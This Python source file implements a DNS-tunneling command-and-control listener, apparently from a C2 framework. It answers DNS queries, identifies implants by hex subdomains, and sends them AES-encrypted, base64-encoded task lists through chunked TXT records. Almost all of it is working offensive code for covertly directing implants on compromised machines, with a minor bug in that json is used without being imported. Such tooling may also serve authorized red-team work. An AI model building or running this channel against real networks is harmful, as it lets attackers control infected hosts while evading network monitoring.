"""
DNS Listener — DNS tunneling C2 channel
"""

import asyncio
import socket
import struct
import base64
import logging
import time
import random
from typing import Optional, Dict, Any, Tuple

from core.server import manager, crypto, C2Profile


class DNSListener:
    """DNS listener using TXT/A/AAAA record queries"""
    
    # DNS record types
    TYPE_A = 1
    TYPE_AAAA = 28
    TYPE_TXT = 16
    TYPE_NS = 2
    TYPE_CNAME = 5
    TYPE_SOA = 6
    TYPE_MX = 15
    
    def __init__(
        self,
        name: str,
        host: str = "0.0.0.0",
        port: int = 53,
        domain: str = "haven.local",
        profile: Optional[C2Profile] = None
    ):
        self.name = name
        self.host = host
        self.port = port
        self.domain = domain
        self.profile = profile or C2Profile()
        self.running = False
        self._sock: Optional[socket.socket] = None
        self._task: Optional[asyncio.Task] = None
        self._cache: Dict[str, Tuple[bytes, float]] = {}
        self._cache_ttl = 60
    
    async def start(self):
        """Start DNS listener"""
        self.running = True
        
        # Create UDP socket
        self._sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self._sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self._sock.bind((self.host, self.port))
        self._sock.setblocking(False)
        
        logging.info(f"[+] DNS listener '{self.name}' on {self.host}:{self.port} (domain: {self.domain})")
        
        # Start handler loop
        self._task = asyncio.create_task(self._handle_loop())
    
    async def _handle_loop(self):
        """Main DNS handling loop"""
        loop = asyncio.get_event_loop()
        
        while self.running and self._sock:
            try:
                data, addr = await loop.sock_recvfrom(self._sock, 512)
                response = self._handle_query(data, addr)
                if response:
                    await loop.sock_sendto(self._sock, response, addr)
            except BlockingIOError:
                await asyncio.sleep(0.01)
            except Exception as e:
                logging.error(f"DNS error: {e}")
                await asyncio.sleep(0.1)
    
    def _handle_query(self, data: bytes, addr: tuple) -> Optional[bytes]:
        """Handle a DNS query and return response"""
        try:
            # Parse header
            transaction_id = data[:2]
            flags = data[2:4]
            qdcount = struct.unpack(">H", data[4:6])[0]
            
            if qdcount == 0:
                return None
            
            # Parse question
            pos = 12
            qname, pos = self._parse_name(data, pos)
            
            if pos + 4 > len(data):
                return None
            
            qtype = struct.unpack(">H", data[pos:pos+2])[0]
            qclass = struct.unpack(">H", data[pos+2:pos+4])[0]
            
            # Check if query is for our domain
            if not qname.endswith(self.domain):
                return None
            
            # Extract implant ID from subdomain
            parts = qname.split('.')
            implant_id = None
            
            # Format: implant_id.domain.com or command.implant_id.domain.com
            if len(parts) >= 3:
                # Check if first part could be implant ID
                first_part = parts[0]
                if len(first_part) == 16 and all(c in "abcdef0123456789" for c in first_part):
                    implant_id = first_part
                elif len(parts) >= 4:
                    implant_id = parts[1] if len(parts[1]) == 16 else None
            
            # Handle different record types
            if qtype == self.TYPE_A:
                return self._handle_a_response(transaction_id, qname, qtype, qclass, implant_id)
            elif qtype == self.TYPE_TXT:
                return self._handle_txt_response(transaction_id, qname, qtype, qclass, implant_id)
            else:
                # NXDOMAIN for other types
                return self._build_response(transaction_id, qname, qtype, qclass, None, 0x8183)
            
        except Exception as e:
            logging.error(f"DNS parse error: {e}")
            return None
    
    def _parse_name(self, data: bytes, pos: int) -> Tuple[str, int]:
        """Parse DNS name with compression"""
        name_parts = []
        jumped = False
        original_pos = pos
        max_iterations = 100
        
        while max_iterations > 0:
            max_iterations -= 1
            if pos >= len(data):
                break
            
            length = data[pos]
            pos += 1
            
            if length == 0:
                break
            
            if (length & 0xC0) == 0xC0:
                # Compression pointer
                if not jumped:
                    original_pos = pos + 1
                offset = ((length & 0x3F) << 8) | data[pos]
                pos = offset
                jumped = True
                continue
            
            if pos + length > len(data):
                break
            
            name_parts.append(data[pos:pos+length].decode('ascii', errors='ignore'))
            pos += length
        
        if not jumped:
            return '.'.join(name_parts), original_pos
        else:
            return '.'.join(name_parts), original_pos
    
    def _handle_a_response(
        self,
        transaction_id: bytes,
        qname: str,
        qtype: int,
        qclass: int,
        implant_id: Optional[str]
    ) -> bytes:
        """Handle A record query"""
        # Return a fake IP address based on implant ID
        if implant_id:
            # Generate IP from implant ID
            ip_parts = [
                int(implant_id[i:i+2], 16) for i in range(0, 8, 2)
            ]
            ip = bytes(ip_parts)
        else:
            # Default response
            ip = bytes([10, 0, 0, 1])
        
        return self._build_response(transaction_id, qname, qtype, qclass, ip, 0x8180)
    
    def _handle_txt_response(
        self,
        transaction_id: bytes,
        qname: str,
        qtype: int,
        qclass: int,
        implant_id: Optional[str]
    ) -> bytes:
        """Handle TXT record query"""
        # Build response data
        if implant_id:
            # Check for pending tasks
            implant = manager.get(implant_id)
            if implant:
                tasks = manager.get_pending_tasks(implant_id)
                response_data = json.dumps({
                    "tasks": tasks,
                    "sleep": implant["sleep"],
                    "jitter": implant["jitter"],
                    "timestamp": int(time.time())
                }).encode()
                
                # Encrypt and base64 encode
                encrypted = crypto.encrypt_aes(response_data)
                encoded = base64.b64encode(encrypted).decode()
                
                # Split into chunks for TXT
                max_chunk = 250
                chunks = [encoded[i:i+max_chunk] for i in range(0, len(encoded), max_chunk)]
                
                # Build response with chunks
                return self._build_txt_response(transaction_id, qname, qtype, qclass, chunks)
        
        # Empty response
        return self._build_txt_response(transaction_id, qname, qtype, qclass, [])
    
    def _build_response(
        self,
        transaction_id: bytes,
        qname: str,
        qtype: int,
        qclass: int,
        rdata: Optional[bytes],
        flags: int = 0x8180
    ) -> bytes:
        """Build DNS response"""
        response = bytearray()
        
        # Header
        response.extend(transaction_id)
        response.extend(struct.pack(">H", flags))
        response.extend(struct.pack(">H", 1))  # QDCOUNT
        response.extend(struct.pack(">H", 1 if rdata else 0))  # ANCOUNT
        response.extend(struct.pack(">H", 0))  # NSCOUNT
        response.extend(struct.pack(">H", 0))  # ARCOUNT
        
        # Question
        for part in qname.split('.'):
            response.append(len(part))
            response.extend(part.encode())
        response.append(0)
        response.extend(struct.pack(">H", qtype))
        response.extend(struct.pack(">H", qclass))
        
        # Answer
        if rdata:
            # Name (compressed)
            response.extend(struct.pack(">H", 0xC000 | 12))
            response.extend(struct.pack(">H", qtype))
            response.extend(struct.pack(">H", qclass))
            response.extend(struct.pack(">I", 300))  # TTL
            
            if qtype == self.TYPE_A:
                response.extend(struct.pack(">H", 4))  # RDLENGTH
                response.extend(rdata)
            elif qtype == self.TYPE_TXT:
                # TXT data
                response.extend(struct.pack(">H", len(rdata) + 1))
                response.append(len(rdata))
                response.extend(rdata)
        
        return bytes(response)
    
    def _build_txt_response(
        self,
        transaction_id: bytes,
        qname: str,
        qtype: int,
        qclass: int,
        chunks: list
    ) -> bytes:
        """Build TXT record response with multiple chunks"""
        response = bytearray()
        
        # Header
        flags = 0x8180
        response.extend(transaction_id)
        response.extend(struct.pack(">H", flags))
        response.extend(struct.pack(">H", 1))  # QDCOUNT
        response.extend(struct.pack(">H", len(chunks) if chunks else 0))  # ANCOUNT
        response.extend(struct.pack(">H", 0))  # NSCOUNT
        response.extend(struct.pack(">H", 0))  # ARCOUNT
        
        # Question
        for part in qname.split('.'):
            response.append(len(part))
            response.extend(part.encode())
        response.append(0)
        response.extend(struct.pack(">H", qtype))
        response.extend(struct.pack(">H", qclass))
        
        # Answer (TXT records)
        for chunk in chunks:
            txt_data = chunk.encode()
            response.extend(struct.pack(">H", 0xC000 | 12))
            response.extend(struct.pack(">H", qtype))
            response.extend(struct.pack(">H", qclass))
            response.extend(struct.pack(">I", 300))
            response.extend(struct.pack(">H", len(txt_data) + 1))
            response.append(len(txt_data))
            response.extend(txt_data)
        
        return bytes(response)
    
    async def stop(self):
        """Stop DNS listener"""
        self.running = False
        if self._task:
            self._task.cancel()
            try:
                await self._task
            except asyncio.CancelledError:
                pass
        if self._sock:
            self._sock.close()
        logging.info(f"[-] DNS listener '{self.name}' stopped")
    
    def is_running(self) -> bool:
        return self.running
    
    def get_info(self) -> Dict[str, Any]:
        return {
            "name": self.name,
            "protocol": "dns",
            "host": self.host,
            "port": self.port,
            "domain": self.domain,
            "running": self.running
        }
